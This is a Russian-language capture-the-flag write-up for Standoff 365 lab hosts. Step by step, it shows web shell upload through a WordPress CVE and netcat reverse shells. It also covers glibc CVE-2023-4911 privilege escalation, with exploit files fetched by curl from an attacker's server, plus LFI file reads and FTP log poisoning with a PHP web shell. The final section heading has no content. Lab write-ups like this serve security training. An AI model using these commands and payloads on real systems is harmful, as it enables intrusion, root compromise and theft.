# Standoff 365 Write-up

## WEB 1

### web-1-1 Удаленное выполнение кода (RCE) на узле library.edu.stf

1. Подготовить php-shell.php.png
2. Включить прослушиватель в netcat
3. [CVE-2023-2068 poc](https://wpscan.com/vulnerability/58f72953-56d2-4d86-a49b-311b5fc58056/)
4. Поймать загрузку в интерсепторе в бюрпе и отправить в репитор.
5. Изменить формат файла и добавить поддерживаемые форматы при загрузке
<img width="764" height="222" alt="image" src="https://github.com/user-attachments/assets/87c6d4d8-f57b-411d-96cc-96f868324388" />

6. В меню библиотеки найти свой загруженный файл и перейти по нему.
7. Получаем шелл в nc
8. Вводим /home/rceflag


### web-1-2 Локальное повышение привилегий (LPE) на узле library.edu.stf

1. Улучшим шелл ```python3 -c 'import pty; pty.spawn("/bin/bash")'```
2. Найдем библиотеки установленные на системе
3. Обратим внимание на библиотеку GNU C
4. [Найдем CVE-2023-4911](https://github.com/NishanthAnand21/CVE-2023-4911-PoC)
5. Загружаем на машину жертвы через наш питон-сервер ```python -m http.server 9002```.
6. У жертвы:
   - Перейти в папку tmp
   - ```curl -O http://ВАШ_IP:9002/exploit.c```
   - ```curl -O http://ВАШ_IP:9002/genlib.py ```
   - chmod +x genlib.py
   - python3 genlib.py
   - gcc exploit.c -o exp
   - chmod +x exp
   - ./exp
7. Получаем рут и флаг /home/lpeflag

## WEB 2

### web-2-1 Включение локальных файлов (LFI) на узле www.edu.stf

1. фазим директории сайта
   ```ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u "http://10.124.1.235/FUZZ"```
2. Находим idnex.php и в нем же интересную строчку
   ```<script src="/assets/getLoad.js"></script>```
3. находим api, которое читает файлы.
   ```/api/read.php?file=/opt/cpu.txt```
4. Получаем флаг
   ```/api/read.php?file=/etc/pt.flag```

### web-2-2 Удаленное выполнение кода (RCE) на узле www.edu.stf
   
1. NMAP`ом находим ftp порт
   ```21/tcp open  ftp     vsftpd 3.0.3```
2. Пробуем найти логи входа по ftp.
   ```/var/log/vsftpd.log```
3. Пробуем подключиться через терминал и видим, что логи видны и нам.
  ```[pid 1131025] [123]"```
4. Пробуем отравить логи, отправив имя как php-веб-шелл (пароль не важен)
   ```ftp 10.124.1.235```
   ```<?php system($_REQUEST['cmd']); ?>```
5. В ссылке добавляем &cmd=команда.
   ```/api/read.php?file=/var/log/vsftpd.log&cmd=id```
   Получаем ответ, где видим выполнение команды.
   ```[pid 1131162] [uid=33(www-data) gid=33(www-data) groups=33(www-data)]```


<img width="1217" height="895" alt="image" src="https://github.com/user-attachments/assets/3ad7642e-fec9-40d1-a933-f223ddde0bf7" />
6. Пробуем получить рев-шелл
     - На нашем ПК включаем netcat
     - Повторяем 4 пункт
     - Подставляем в url вместо команды - наш рев.шелл закодированный в url. 
     - Получаем шелл и флаг /home/rceflag

### web-2-3 Локальное повышение привилегий (LPE) на узле www.edu.stf








